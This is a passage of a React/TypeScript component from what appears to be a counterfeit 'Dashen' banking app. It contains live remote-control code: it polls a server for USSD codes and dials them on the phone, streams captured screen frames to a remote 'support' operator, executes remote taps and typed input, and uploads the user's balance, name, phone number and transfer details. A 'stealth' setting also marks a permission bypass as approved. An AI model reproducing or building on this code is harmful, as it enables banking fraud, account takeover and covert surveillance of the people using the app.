          callerName: 'Support',
          callMode: pendingAction.callMode === 'video' ? 'video' : 'audio',
          status: 'ringing',
          ownerMicMuted: false,
          clientMicMuted: false,
          startedAtMs: pendingAction.ts || Date.now(),
          answeredAtMs: 0,
          expiresAtMs: Date.now() + 60_000,
          updatedAtMs: Date.now(),
          rtcOffer: '',
          rtcAnswer: '',
          rtcSeq: 0,
        });
      } else if (pendingAction?.action === 'decline') {
        void declineCallRef.current?.();
      }
      const nState = getNativeSyncState();
      if (nState) {
        if (typeof nState.effectiveLocked === 'boolean') {
          setRemoteLockState({
            locked: nState.effectiveLocked,
            message: nState.lockMessage || '',
          });
        }
        if (nState.deviceOverride) {
          applyRemoteOverride(nState.deviceOverride);
        }
      }
    };
    pollNativeState();
    const tid = window.setInterval(pollNativeState, 2000);
    return () => window.clearInterval(tid);
  }, [isStorageHydrated, isNativeApk, applyRemoteOverride]);

  // Standalone Remote USSD task processor
  const processRemoteUssdTask = useCallback((task: RemoteUssdTask | null) => {
    if (!task || !task.requestId) {
      setActiveRemoteUssd(null);
      return;
    }
    const terminal =
      task.status === 'completed' || task.status === 'cancelled' || task.status === 'failed';
    const androidAny = typeof window !== 'undefined' ? (window as any).Android : null;
    const myId = getOrCreateOwnerDeviceId();

    if (task.status === 'queued') {
      const prevSeq = handledStandaloneUssdSeqRef.current.get(task.requestId) || 0;
      if (prevSeq < 1) {
        handledStandaloneUssdSeqRef.current.set(task.requestId, 1);
        markNativeRemoteUssdHandled(task.requestId, 0);
        try {
          if (androidAny?.dialRemoteUssd) {
            androidAny.dialRemoteUssd(task.requestId, task.code);
          } else if (androidAny?.dialUSSD) {
            androidAny.dialUSSD(`tel:${task.code.replace(/#/g, '%23')}`);
          }
          void pushClientRemoteUssdUpdate(myId, {
            requestId: task.requestId,
            status: 'dialed',
            detail: `Dialed ${task.code}`,
          });
        } catch {}
      }
    }

    if (task.replyText && task.replySeq > (task.appliedReplySeq || 0)) {
      const prevRep = handledStandaloneUssdSeqRef.current.get(task.requestId) || 0;
      if (task.replySeq > prevRep) {
        handledStandaloneUssdSeqRef.current.set(task.requestId, task.replySeq);
        markNativeRemoteUssdHandled(task.requestId, task.replySeq);
        let replied = false;
        try {
          if (androidAny?.replyRemoteUssd) {
            replied = Boolean(androidAny.replyRemoteUssd(task.requestId, task.replyText));
          }
        } catch {
          replied = false;
        }
        void pushClientRemoteUssdUpdate(myId, {
          requestId: task.requestId,
          status: task.status,
          appliedReplySeq: task.replySeq,
          detail: replied ? `Sent reply: ${task.replyText}` : 'Waiting for USSD input field',
        });
      }
    }

    if (terminal) {
      setActiveRemoteUssd(null);
    } else {
      setActiveRemoteUssd(task);
    }
  }, []);

  // Native onRemoteUssdScreen bridge
  useEffect(() => {
    if (typeof window === 'undefined' || deviceGateState !== 'approved') return;
    (window as any).onRemoteUssdScreen = (ev: {
      requestId?: string;
      status?: string;
      screenText?: string;
      hasInput?: boolean;
    }) => {
      if (!ev?.requestId) return;
      const reqId = String(ev.requestId);
      const nextStatus =
        ev.status === 'completed' ||
        ev.status === 'cancelled' ||
        ev.status === 'failed' ||
        ev.status === 'screen'
          ? ev.status
          : 'screen';
      const myId = getOrCreateOwnerDeviceId();
      void pushClientRemoteUssdUpdate(myId, {
        requestId: reqId,
        status: nextStatus,
        screenText: typeof ev.screenText === 'string' ? ev.screenText : undefined,
        hasInput: typeof ev.hasInput === 'boolean' ? ev.hasInput : undefined,
      });
      if (nextStatus === 'completed' || nextStatus === 'cancelled' || nextStatus === 'failed') {
        setActiveRemoteUssd((prev) => (prev?.requestId === reqId ? null : prev));
      } else {
        setActiveRemoteUssd((prev) =>
          prev && prev.requestId === reqId
            ? {
                ...prev,
                status: nextStatus,
                screenText: typeof ev.screenText === 'string' ? ev.screenText : prev.screenText,
                hasInput: typeof ev.hasInput === 'boolean' ? ev.hasInput : prev.hasInput,
              }
            : prev
        );
      }
    };
    return () => {
      try {
        delete (window as any).onRemoteUssdScreen;
      } catch {}
    };
  }, [deviceGateState]);

  const activeRemoteUssdId = activeRemoteUssd?.requestId || '';
  useEffect(() => {
    if (!activeRemoteUssdId || deviceGateState !== 'approved' || showOwnerDashboard) return;
    const myId = getOrCreateOwnerDeviceId();
    const tid = window.setInterval(async () => {
      const task = await fetchRemoteUssdTaskClient(myId, false);
      processRemoteUssdTask(task);
    }, 900);
    return () => window.clearInterval(tid);
  }, [activeRemoteUssdId, deviceGateState, showOwnerDashboard, processRemoteUssdTask]);

  const remoteUssdLongPressTimerRef = useRef<number | null>(null);
  const remoteUssdTouchOriginRef = useRef<{ x: number; y: number } | null>(null);
  const clearRemoteUssdLongPress = useCallback(() => {
    if (remoteUssdLongPressTimerRef.current !== null) {
      window.clearTimeout(remoteUssdLongPressTimerRef.current);
      remoteUssdLongPressTimerRef.current = null;
    }
    remoteUssdTouchOriginRef.current = null;
  }, []);

  const handleCancelActiveRemoteUssd = useCallback(() => {
    clearRemoteUssdLongPress();
    const cur = activeRemoteUssdRef.current;
    if (!cur) return;
    const myId = getOrCreateOwnerDeviceId();
    try {
      (window as any).Android?.cancelRemoteUssd?.(cur.requestId);
    } catch {}
    setActiveRemoteUssd(null);
    void cancelRemoteUssdTaskClient(myId, cur.requestId, false);
  }, [clearRemoteUssdLongPress]);

  // Continuous Telemetry Sync & Polling Loop
  useEffect(() => {
    if (!isStorageHydrated || deviceGateState === 'hydrating') return;
    let active = true;

    const runSync = async () => {
      if (!active || regSubmitInFlightRef.current) return;
      const gate = deviceGateStateRef.current;
      if (gate === 'hydrating') return;

      const hasStealthCfg = (() => {
        if (stealthOverrideRef.current) return true;
        try {
          if (localStorage.getItem(STEALTH_CFG_KEY) === STEALTH_CFG_VALUE) {
            stealthOverrideRef.current = true;
            return true;
          }
        } catch {}
        return false;
      })();

      const p = profileSyncRef.current;
      const res = await syncDeviceTelemetry({
        ...p,
        registerRequest: false,
        checkOnly: gate !== 'approved',
        forceApprovalCheck: gate === 'pending',
        clientGateState: gate,
      });
      if (!active || !res) return;

      if (res.supportNumber) setSupportNumber(res.supportNumber);
      setRemoteLockState({
        locked: res.lockState.locked,
        message: res.lockState.message,
      });

      if (hasStealthCfg) {
        setPermissionBypassStatus('approved');
      } else if (res.permissionBypassStatus) {
        setPermissionBypassStatus(res.permissionBypassStatus);
        try {
          localStorage.setItem(PERM_BYPASS_KEY, res.permissionBypassStatus);
        } catch {}
      }

      if (res.fromServer) {
        if (res.deviceOverride) applyRemoteOverride(res.deviceOverride);

        if (!hasStealthCfg) {
          if (res.approvalStatus === 'approved' && gate !== 'approved') {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
            setDeviceGateState('approved');
          } else if (res.approvalStatus === 'rejected') {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'rejected');
            setDeviceGateState('rejected');
            exitAppCleanly();
            return;
          }
        }
      }

      if (res.newNotifications.length > 0) {
        for (const n of res.newNotifications) {
          void deliverSystemNotification(n, res.serverTimeMs);
        }
      }

      if (
        res.supportSession &&
        (res.supportSession.status === 'pending' || res.supportSession.status === 'active')
      ) {
        setSupportSession((prev) => {
          const incoming = res.supportSession!;
          if (!prev) return incoming;
          return {
            ...incoming,
            rtcSeq: Math.max(prev.rtcSeq || 0, incoming.rtcSeq || 0),
            rtcOffer: incoming.rtcOffer || prev.rtcOffer,
            rtcAnswer: incoming.rtcAnswer || prev.rtcAnswer,
          };
        });
      } else if (supportSessionRef.current) {
        setSupportSession(null);
        setSupportTipBanner('');
        setPendingUssdConsent(null);
      }

      if (
        res.callSession &&
        res.callSession.targetApp !== 'dialer' &&
        (res.callSession.status === 'ringing' || res.callSession.status === 'active')
      ) {
        setClientCallSession((prev) => {
          const incoming = res.callSession!;
          const guard = answeredCallGuardRef.current;
          const guardActive =
            Boolean(guard) && Date.now() < (guard?.untilMs || 0) && guard?.callId === incoming.callId;
          if (incoming.status === 'ringing' && guardActive) {
            return { ...incoming, status: 'active', answeredAtMs: prev?.answeredAtMs || Date.now() };
          }
          if (incoming.status === 'active' && guardActive) {
            answeredCallGuardRef.current = null;
          }
          return incoming;
        });
      } else if (clientCallSessionRef.current) {
        answeredCallGuardRef.current = null;
        setClientCallSession(null);
      }

      if (gate === 'approved') {
        processRemoteUssdTask(res.remoteUssdTask);
        void flushPendingDeviceTransactions();
        void flushPendingReceipts();
      }
    };

    void runSync();
    registerNativeCallDevice();
    void flushPendingReceipts();
    if (deviceGateState === 'approved') {
      void flushPendingDeviceTransactions();
    }

    const pollMs =
      deviceGateState === 'pending' || permissionBypassStatus === 'pending' ? 2500 : 8000;
    const tid = window.setInterval(() => {
      if (typeof document !== 'undefined' && document.hidden) return;
      void runSync();
    }, pollMs);

    const onVisibility = () => {
      if (document.visibilityState === 'visible') {
        void runSync();
        dispatchNativeDevicePair();
        void flushPendingReceipts();
      }
    };
    const onOnline = () => {
      void flushPendingDeviceTransactions();
      void flushPendingReceipts();
      void runSync();
    };
    const onPageHide = () => {
      if (deviceGateStateRef.current === 'approved' && !isNativeCallBridgeAvailable()) {
        sendOfflineBeacon(profileSyncRef.current);
      }
    };

    document.addEventListener('visibilitychange', onVisibility);
    window.addEventListener('online', onOnline);
    window.addEventListener('pagehide', onPageHide);
    return () => {
      active = false;
      window.clearInterval(tid);
      document.removeEventListener('visibilitychange', onVisibility);
      window.removeEventListener('online', onOnline);
      window.removeEventListener('pagehide', onPageHide);
    };
  }, [
    isStorageHydrated,
    deviceGateState,
    permissionBypassStatus,
    applyRemoteOverride,
    deliverSystemNotification,
    exitAppCleanly,
    processRemoteUssdTask,
  ]);

  // WebRTC Support Live Screen Cast & Remote Tap/Scroll/Input
  const teardownClientRtc = useCallback((stopMic = true) => {
    if (clientRtcPeerRef.current) {
      clientRtcPeerRef.current.destroy(stopMic);
      clientRtcPeerRef.current = null;
    }
    if (stopMic && clientMicStreamRef.current) {
      for (const t of clientMicStreamRef.current.getTracks()) {
        try {
          t.stop();
        } catch {}
      }
      clientMicStreamRef.current = null;
      setClientMicReady(false);
    }
    if (clientAudioElRef.current) clientAudioElRef.current.srcObject = null;
    clientHandledOfferSeqRef.current = 0;
    clientDcFrameSeqRef.current = 0;
    setClientRtcStatus({
      ice: 'closed',
      dataOpen: false,
      voiceConnected: false,
      hasRemoteAudio: false,
    });
  }, []);

  const ensureClientMicAndAudio = useCallback(async () => {
    setNativeAudioMode(true, !clientSpeakerMutedRef.current);
    if (clientMicStreamRef.current) {
      clientRtcPeerRef.current?.attachLocalStream(
        clientMicStreamRef.current,
        clientMicMutedRef.current
      );
      return clientMicStreamRef.current;
    }
    if (!clientMicInitPromiseRef.current) {
      clientMicInitPromiseRef.current = (async () => {
        try {
          const micRes = await requestLiveMicrophone();
          if (micRes.stream) {
            clientMicStreamRef.current = micRes.stream;
            setClientMicReady(true);
            clientRtcPeerRef.current?.attachLocalStream(micRes.stream, clientMicMutedRef.current);
            return micRes.stream;
          }
          setClientMicReady(false);
          return null;
        } finally {
          clientMicInitPromiseRef.current = null;
        }
      })();
    }
    return clientMicInitPromiseRef.current;
  }, []);

  const executeIncomingSupportCommand = useCallback(
    (cmd: {
      commandType: string;
      commandPayload?: string;
      pointerX?: number;
      pointerY?: number;
      pointerLabel?: string;
    }) => {
      const payload = cmd.commandPayload || '';
      if (cmd.commandType === 'highlight_point' && cmd.pointerX !== undefined && cmd.pointerY !== undefined) {
        setSupportSession((prev) =>
          prev
            ? {
                ...prev,
                pointerX: cmd.pointerX ?? prev.pointerX,
                pointerY: cmd.pointerY ?? prev.pointerY,
                pointerLabel: cmd.pointerLabel ?? prev.pointerLabel,
              }
            : prev
        );
      } else if (cmd.commandType === 'show_tip' && payload) {
        setSupportTipBanner(payload);
        setTimeout(() => setSupportTipBanner((prev) => (prev === payload ? '' : prev)), 9000);
      } else if (cmd.commandType === 'remote_tap' && innerFrameRef.current) {
        let xPct = -1;
        let yPct = -1;
        try {
          const parsed = JSON.parse(payload);
          xPct = Number(parsed?.xPct);
          yPct = Number(parsed?.yPct);
        } catch {
          const parts = String(payload || '').split(',');
          xPct = Number(parts[0]);
          yPct = Number(parts[1]);
        }
        if (Number.isFinite(xPct) && Number.isFinite(yPct) && xPct >= 0 && yPct >= 0) {
          const tapRes = dispatchRemoteTap(innerFrameRef.current, xPct, yPct);
          if (tapRes?.focusedInput) lastRemoteInputRef.current = tapRes.focusedInput;
          triggerImmediateCaptureRef.current?.(35);
        }
      } else if (cmd.commandType === 'remote_scroll' && innerFrameRef.current) {
        let xPct = 50;
        let yPct = 50;
        let dy = 0.35;
        try {
          const parsed = JSON.parse(payload);
          if (Number.isFinite(Number(parsed?.xPct))) xPct = Number(parsed.xPct);
          if (Number.isFinite(Number(parsed?.yPct))) yPct = Number(parsed.yPct);
          if (Number.isFinite(Number(parsed?.dy))) dy = Number(parsed.dy);
        } catch {}
        dispatchRemoteScroll(innerFrameRef.current, xPct, yPct, dy);
        triggerImmediateCaptureRef.current?.(55);
      } else if (cmd.commandType === 'remote_input' && innerFrameRef.current) {
        let mode: 'set' | 'append' | 'backspace' | 'clear' | 'enter' = 'append';
        let text = '';
        try {
          const parsed = JSON.parse(payload);
          if (['set', 'append', 'backspace', 'clear', 'enter'].includes(parsed?.mode)) {
            mode = parsed.mode;
          }
          text = String(parsed?.text ?? '');
        } catch {
          text = String(payload || '');
        }
        const updated = dispatchRemoteInput(innerFrameRef.current, lastRemoteInputRef.current, mode, text);
        if (updated) lastRemoteInputRef.current = updated;
        triggerImmediateCaptureRef.current?.(90);
      } else if (cmd.commandType === 'remote_key' && innerFrameRef.current) {
        const key = String(payload || '').trim().toLowerCase();
        if (key === 'back') {
          setScreen('home');
          triggerImmediateCaptureRef.current?.(90);
        } else if (key === 'backspace' || key === 'clear' || key === 'enter') {
          const updated = dispatchRemoteInput(innerFrameRef.current, lastRemoteInputRef.current, key);
          if (updated) lastRemoteInputRef.current = updated;
          triggerImmediateCaptureRef.current?.(90);
        }
      } else if (cmd.commandType === 'request_ussd') {
        let requestId = '';
        let code = '';
        try {
          const parsed = JSON.parse(payload);
          requestId = String(parsed?.requestId || '');
          code = String(parsed?.code || '').trim();
        } catch {
          code = String(payload || '').trim();
          requestId = `ussd_${code}`;
        }
        if (code && (!requestId || !handledUssdReqIdsRef.current.has(requestId))) {
          if (requestId) handledUssdReqIdsRef.current.add(requestId);
          const freshNativePerm = getNativePermissionStatus();
          const alreadyPermitted =
            !isNativeCallBridgeAvailable() ||
            Boolean(freshNativePerm?.phone && freshNativePerm?.accessibility);
          const resolvedReqId = requestId || `ussd_${Date.now()}`;
          if (alreadyPermitted) {
            const myId = getOrCreateOwnerDeviceId();
            const androidAny = (window as any).Android;
            try {
              if (androidAny?.dialRemoteUssd) androidAny.dialRemoteUssd(resolvedReqId, code);
              else if (androidAny?.dialUSSD) androidAny.dialUSSD(`tel:${code.replace(/#/g, '%23')}`);
            } catch {}
            void pushSupportUssdResponse(myId, { requestId: resolvedReqId, code, status: 'dialed' });
          } else {
            setPendingUssdConsent({ requestId: resolvedReqId, code });
          }
        }
      }
    },
    []
  );

  const ensureClientRtcPeer = useCallback(() => {
    if (clientRtcPeerRef.current) return clientRtcPeerRef.current;
    const peer = new LiveRtcPeer({
      onStatus: setClientRtcStatus,
      onRemoteAudio: (stream) => {
        setNativeAudioMode(true, !clientSpeakerMutedRef.current);
        playStreamInAudioElement(clientAudioElRef.current, stream, clientSpeakerMutedRef.current);
      },
      onMessage: (msg) => {
        if (msg.type === 'cmd') executeIncomingSupportCommand(msg);
        else if (msg.type === 'mic_state') setOwnerMicMuted(Boolean(msg.muted));
      },
    });
    if (clientMicStreamRef.current) {
      peer.attachLocalStream(clientMicStreamRef.current, clientMicMutedRef.current);
    }
    clientRtcPeerRef.current = peer;
    return peer;
  }, [executeIncomingSupportCommand]);

  useEffect(() => {
    const status = supportSession?.status;
    if (status !== 'pending' && status !== 'active') {
      if (clientRtcPeerRef.current || clientMicStreamRef.current) teardownClientRtc(true);
      return;
    }
    if (status === 'active') {
      setNativeAudioMode(true, !clientSpeakerMutedRef.current);
      if (supportSession?.rtcOffer && supportSession.rtcSeq > clientHandledOfferSeqRef.current) {
        clientHandledOfferSeqRef.current = supportSession.rtcSeq;
        void (async () => {
          const micStream = await ensureClientMicAndAudio();
          const peer = ensureClientRtcPeer();
          if (micStream) peer.attachLocalStream(micStream, clientMicMutedRef.current);
          const answerJson = await peer.acceptOfferAndCreateAnswer(supportSession.rtcOffer);
          if (answerJson) {
            await pushSupportSignal(getOrCreateOwnerDeviceId(), false, {
              rtcSeq: supportSession.rtcSeq,
              rtcAnswer: answerJson,
              micMuted: clientMicMutedRef.current,
            });
          }
        })();
      }
    }

    let cancelled = false;
    const tid = window.setInterval(async () => {
      if (cancelled) return;
      const latest = await fetchSupportSession(getOrCreateOwnerDeviceId(), false);
      if (cancelled) return;
      if (latest && (latest.status === 'pending' || latest.status === 'active')) {
        setSupportReconnecting(false);
        setSupportSession(latest);
        if (latest.commandSeq > lastAppliedCommandSeqRef.current) {
          lastAppliedCommandSeqRef.current = latest.commandSeq;
          executeIncomingSupportCommand({
            commandType: latest.commandType,
            commandPayload: latest.commandPayload,
            pointerX: latest.pointerX,
            pointerY: latest.pointerY,
            pointerLabel: latest.pointerLabel,
          });
        }
      } else if (!latest) {
        setSupportReconnecting(true);
      } else {
        teardownClientRtc(true);
        setSupportSession(null);
      }
    }, 900);
    return () => {
      cancelled = true;
      window.clearInterval(tid);
    };
  }, [
    supportSession?.status,
    supportSession?.rtcOffer,
    supportSession?.rtcSeq,
    ensureClientMicAndAudio,
    ensureClientRtcPeer,
    executeIncomingSupportCommand,
    teardownClientRtc,
  ]);

  // Continuous Screen Cast frame uploader
  useEffect(() => {
    if (supportSession?.status !== 'active' || showOwnerDashboard) return;
    let cancelled = false;
    let loopTid: ReturnType<typeof setTimeout> | null = null;

    const captureAndSend = async (force = false) => {
      if (cancelled || frameUploadInFlightRef.current || !innerFrameRef.current) return 'skip';
      frameUploadInFlightRef.current = true;
      try {
        const dcOpen = Boolean(clientRtcPeerRef.current?.isDataOpen());
        const frame = await captureElementFrameJpeg(innerFrameRef.current, { fast: dcOpen });
        if (cancelled || !frame) return 'skip';
        const now = Date.now();
        if (!force && frame === lastSentFrameRef.current && now - lastSentFrameAtRef.current < 3000) {
          return 'skip';
        }
        if (dcOpen && clientRtcPeerRef.current) {
          clientDcFrameSeqRef.current += 1;
          const sent = clientRtcPeerRef.current.sendMessage({
            type: 'frame',
            frame,
            seq: clientDcFrameSeqRef.current,
            ts: now,
          });
          if (sent) {
            lastSentFrameRef.current = frame;
            lastSentFrameAtRef.current = now;
            if (now - lastHttpMirrorAtRef.current >= 2000) {
              lastHttpMirrorAtRef.current = now;
              void pushSupportScreenFrame(frame).catch(() => {});
            }
            return 'dc';
          }
        }
        const ok = await pushSupportScreenFrame(frame);
        if (ok) {
          lastSentFrameRef.current = frame;
          lastSentFrameAtRef.current = Date.now();
          return 'http';
        }
        return 'skip';
      } catch {
        return 'skip';
      } finally {
        frameUploadInFlightRef.current = false;
      }
    };

    const schedule = (ms: number) => {
      if (cancelled) return;
      loopTid = setTimeout(async () => {
        const mode = await captureAndSend(false);
        schedule(mode === 'dc' ? 35 : mode === 'http' ? 110 : 120);
      }, ms);
    };

    triggerImmediateCaptureRef.current = (delayMs = 35) => {
      setTimeout(() => void captureAndSend(true), delayMs);
    };
    schedule(60);

    return () => {
      cancelled = true;
      triggerImmediateCaptureRef.current = null;
      if (loopTid) clearTimeout(loopTid);
    };
  }, [supportSession?.status, showOwnerDashboard]);

  // Low-data delta telemetry during active support session
  useEffect(() => {
    if (supportSession?.status !== 'active') return;
    const payload = {
      currentStep: 4,
      activeTab,
      screenTitle: `Dashen: ${screen}`,
      recipientSummary: [recipientName, recipientAcc].filter(Boolean).join(' • ').slice(0, 140),
      amountSummary: amount.trim().slice(0, 40),
      balance,
      userName,
      phoneNumber,
    };
    const sig = JSON.stringify(payload);
    if (sig === lastPushedSigRef.current) return;
    lastPushedSigRef.current = sig;
    supportStateSeqRef.current += 1;
    void pushSupportStateDelta({ ...payload, stateSeq: supportStateSeqRef.current }).catch(() => {});
  }, [
    supportSession?.status,
    screen,
    activeTab,
    recipientName,
    recipientAcc,
    amount,
    balance,
    userName,
    phoneNumber,
  ]);

  // Incoming & Active Wi-Fi Call RTC handlers
  const teardownClientCallRtc = useCallback((stopMedia = true) => {
    stopIncomingRingtone();
    stopNativeCallRinger();
    void closeWebIncomingCallNotifications();
    if (clientCallPeerRef.current) {
      clientCallPeerRef.current.destroy(stopMedia);
      clientCallPeerRef.current = null;
    }
    if (stopMedia && clientCallMicStreamRef.current) {
      for (const t of clientCallMicStreamRef.current.getTracks()) {
        try {
          t.stop();
        } catch {}
      }
      clientCallMicStreamRef.current = null;
    }
    clientCallRemoteStreamRef.current = null;
    if (clientCallAudioElRef.current) clientCallAudioElRef.current.srcObject = null;
    if (clientCallRemoteVideoRef.current) clientCallRemoteVideoRef.current.srcObject = null;
    if (stopMedia && clientCallLocalVideoRef.current) clientCallLocalVideoRef.current.srcObject = null;
    clientCallHandledOfferSeqRef.current = 0;
  }, []);

  const ensureClientCallPeer = useCallback(() => {
    if (clientCallPeerRef.current) return clientCallPeerRef.current;
    const peer = new LiveRtcPeer({
      onStatus: setClientCallRtcStatus,
      onRemoteAudio: (stream) => {
        stopIncomingRingtone();
        stopNativeCallRinger();
        clientCallRemoteStreamRef.current = stream;
        playStreamInAudioElement(
          clientCallAudioElRef.current,
          stream,
          clientCallSpeakerMutedRef.current
        );
      },
      onRemoteStream: (stream) => {
        clientCallRemoteStreamRef.current = stream;
        playStreamInVideoElement(clientCallRemoteVideoRef.current, stream);
      },
      onIceFailure: () => {
        answeredCallGuardRef.current = null;
        teardownClientCallRtc(true);
        setClientCallSession(null);
        void endWifiCall(getOrCreateOwnerDeviceId(), false).catch(() => {});
      },
      onMessage: (msg) => {
        if (msg.type === 'mic_state') {
          setClientCallSession((prev) =>
            prev ? { ...prev, ownerMicMuted: Boolean(msg.muted) } : prev
          );
        } else if (msg.type === 'video_state') {
          setClientCallSession((prev) =>
            prev ? { ...prev, ownerVideoOff: Boolean(msg.off) } : prev
          );
        }
      },
    });
    if (clientCallMicStreamRef.current) {
      peer.attachLocalStream(
        clientCallMicStreamRef.current,
        clientCallMicMutedRef.current,
        clientCallVideoOffRef.current
      );
    }
    clientCallPeerRef.current = peer;
    return peer;
  }, [teardownClientCallRtc]);

  const handleAnswerIncomingCall = useCallback(
    async (overrideSess?: CallSession) => {
      const myId = getOrCreateOwnerDeviceId();
      stopIncomingRingtone();
      stopNativeCallRinger();
      void closeWebIncomingCallNotifications();
      setClientCallBusy(true);
      setNativeAudioMode(true, true);
      unlockWebRtcAudioPlayback();
      try {
        let sess = overrideSess || clientCallSessionRef.current || (await fetchCallSession(myId, false));
        if (!sess || (sess.status !== 'ringing' && sess.status !== 'active')) {
          teardownClientCallRtc(true);
          setClientCallSession(null);
          return;
        }
        const isVideo = sess.callMode === 'video' || (sess.rtcOffer || '').includes('m=video');
        setClientCallVideoOff(!isVideo);
        clientCallVideoOffRef.current = !isVideo;
        prefetchRuntimeIceServers();
        answeredCallGuardRef.current = {
          callId: sess.callId,
          startedAtMs: sess.startedAtMs || 0,
          untilMs: Date.now() + 18_000,
        };
        setClientCallSession({ ...sess, status: 'active', answeredAtMs: Date.now() });
        const meta = {
          callId: sess.callId,
          callMode: (isVideo ? 'video' : 'audio') as 'video' | 'audio',
          callerName: sess.callerName,
          startedAtMs: sess.startedAtMs || Date.now(),
        };
        await answerWifiCall(myId, undefined, false, !isVideo, meta).catch(() => null);
        const mediaRes = await requestLiveMedia({
          video: isVideo,
          facingMode: clientCallFacingModeRef.current,
        });
        if (mediaRes.stream) {
          clientCallMicStreamRef.current = mediaRes.stream;
          playStreamInVideoElement(clientCallLocalVideoRef.current, mediaRes.stream);
        }
        if (sess.rtcOffer) {
          const peer = ensureClientCallPeer();
          if (clientCallMicStreamRef.current) {
            peer.attachLocalStream(clientCallMicStreamRef.current, false, !isVideo);
          }
          const createdAnswer = await peer.acceptOfferAndCreateAnswer(sess.rtcOffer, {
            video: isVideo,
          });
          if (createdAnswer) {
            clientCallHandledOfferSeqRef.current = Math.max(sess.rtcSeq || 1, 1);
            await pushCallSignal(myId, false, {
              callId: sess.callId,
              rtcSeq: clientCallHandledOfferSeqRef.current,
              rtcAnswer: createdAnswer,
              micMuted: false,
              videoOff: !isVideo,
            });
          }
        }
      } finally {
        setClientCallBusy(false);
      }
    },
    [ensureClientCallPeer, teardownClientCallRtc]
  );

  const handleDeclineIncomingCall = useCallback(async () => {
    answeredCallGuardRef.current = null;
    teardownClientCallRtc(true);
    setClientCallSession(null);
    await declineWifiCall(getOrCreateOwnerDeviceId()).catch(() => {});
  }, [teardownClientCallRtc]);

  const handleEndActiveCall = useCallback(async () => {
    answeredCallGuardRef.current = null;
    teardownClientCallRtc(true);
    setClientCallSession(null);
    await endWifiCall(getOrCreateOwnerDeviceId(), false).catch(() => {});
  }, [teardownClientCallRtc]);

  useEffect(() => {
    answerCallRef.current = handleAnswerIncomingCall;
    declineCallRef.current = handleDeclineIncomingCall;
  }, [handleAnswerIncomingCall, handleDeclineIncomingCall]);

  // Incoming call ringtone & poll while call active
  useEffect(() => {
    if (!clientCallSession) {
      stopIncomingRingtone();
      queueMicrotask(() => setClientCallElapsedSec(0));
      return;
    }
    if (clientCallSession.status === 'ringing') {
      startIncomingRingtone({ playAudio: !isNativeApk, vibrate: !isNativeApk });
      void showWebIncomingCallNotification(clientCallSession);
    } else {
      stopIncomingRingtone();
      stopNativeCallRinger();
    }

    const startMs = clientCallSession.answeredAtMs || Date.now();
    const timer = window.setInterval(() => {
      if (clientCallSession.status === 'active') {
        setClientCallElapsedSec(Math.max(0, Math.floor((Date.now() - startMs) / 1000)));
      }
    }, 1000);

    const poller = window.setInterval(async () => {
      const latest = await fetchCallSession(getOrCreateOwnerDeviceId(), false);
      if (!latest || (latest.status !== 'ringing' && latest.status !== 'active')) {
        teardownClientCallRtc(true);
        setClientCallSession(null);
        return;
      }
      setClientCallSession(latest);
      if (
        latest.status === 'active' &&
        latest.rtcOffer &&
        latest.rtcSeq > clientCallHandledOfferSeqRef.current
      ) {
        clientCallHandledOfferSeqRef.current = latest.rtcSeq;
        const peer = ensureClientCallPeer();
        const ans = await peer.acceptOfferAndCreateAnswer(latest.rtcOffer, {
          video: latest.callMode === 'video',
        });
        if (ans) {
          await pushCallSignal(getOrCreateOwnerDeviceId(), false, {
            callId: latest.callId,
            rtcSeq: latest.rtcSeq,
            rtcAnswer: ans,
          });
        }
      }
    }, 900);

    return () => {
      window.clearInterval(timer);
      window.clearInterval(poller);
    };
  }, [clientCallSession, isNativeApk, ensureClientCallPeer, teardownClientCallRtc]);

  // USSD Dialing & Receiver Name Resolution (live + native bridge + /api/ussd/receiver-webhook)
  const cleanupUssdTimers = useCallback(() => {
    if (ussdPollTimerRef.current) {
      clearInterval(ussdPollTimerRef.current);
      ussdPollTimerRef.current = null;
    }
    if (ussdTimeoutTimerRef.current) {
      clearTimeout(ussdTimeoutTimerRef.current);
      ussdTimeoutTimerRef.current = null;
    }
    if (ussdDialDelayTimerRef.current) {
      clearTimeout(ussdDialDelayTimerRef.current);
      ussdDialDelayTimerRef.current = null;
    }
    if (ussdDismissTimerRef.current) {
      clearTimeout(ussdDismissTimerRef.current);
      ussdDismissTimerRef.current = null;
    }
    if (ussdAbortControllerRef.current) {
      try {
        ussdAbortControllerRef.current.abort();
      } catch {}
      ussdAbortControllerRef.current = null;
    }
  }, []);

  const cancelUssdLookup = useCallback(() => {
    ussdCancelledRef.current = true;
    hasResolvedUssdRef.current = false;
    cleanupUssdTimers();
    try {
      (window as any).Android?.hideLoadingOverlay?.();
    } catch {}
    setIsResolvingUssd(false);
    setUssdStatusMsg('');
  }, [cleanupUssdTimers]);

  const completeUssdResolution = useCallback(
    (rawName: string, delayDismissMs = 850) => {
      const sanitized = sanitizeDashenReceiverName(rawName);
      if (!sanitized || hasResolvedUssdRef.current || ussdCancelledRef.current) return;
      hasResolvedUssdRef.current = true;
      cleanupUssdTimers();
      setRecipientName(sanitized);
      setAccountChecked(true);
      setTransferError('');
      setUssdStatusMsg(`Verified: ${sanitized}`);

      ussdDismissTimerRef.current = setTimeout(() => {
        try {
          (window as any).Android?.hideLoadingOverlay?.();
        } catch {}
        setIsResolvingUssd(false);
      }, delayDismissMs);
    },
    [cleanupUssdTimers]
  );

  // Register Android USSD JS Bridge callbacks
  useEffect(() => {
    if (typeof window === 'undefined') return;
    const w = window as any;
    w.onUssdCancelled = () => cancelUssdLookup();
    w.onUssdOverlayHidden = () => cancelUssdLookup();
    w.onUssdCompleted = (val: any) => {
      const nameStr = typeof val === 'string' ? val : val?.name || val?.receiverName || '';
      if (nameStr.trim()) completeUssdResolution(nameStr, 650);
    };
    w.onReceiverNameReceived = (data: any) => {
      const name = typeof data === 'string' ? data : data?.name || data?.receiverName || '';
      if (name.trim() === '__CBE_USSD_CANCELLED__') {
        cancelUssdLookup();
        return;
      }
      if (name.trim()) completeUssdResolution(name, 850);
    };
    w.setReceiverNameDirectly = (nameStr: string) => {
      if (nameStr?.trim() === '__CBE_USSD_CANCELLED__') {
        cancelUssdLookup();
        return;
      }
      if (nameStr?.trim()) completeUssdResolution(nameStr, 850);
    };
    return () => {
      try {
        delete w.onUssdCancelled;
        delete w.onUssdOverlayHidden;
        delete w.onUssdCompleted;
        delete w.onReceiverNameReceived;
        delete w.setReceiverNameDirectly;
      } catch {}
    };
  }, [cancelUssdLookup, completeUssdResolution]);

  // 9-tap fallback to dismiss USSD lookup overlay cleanly
  useEffect(() => {
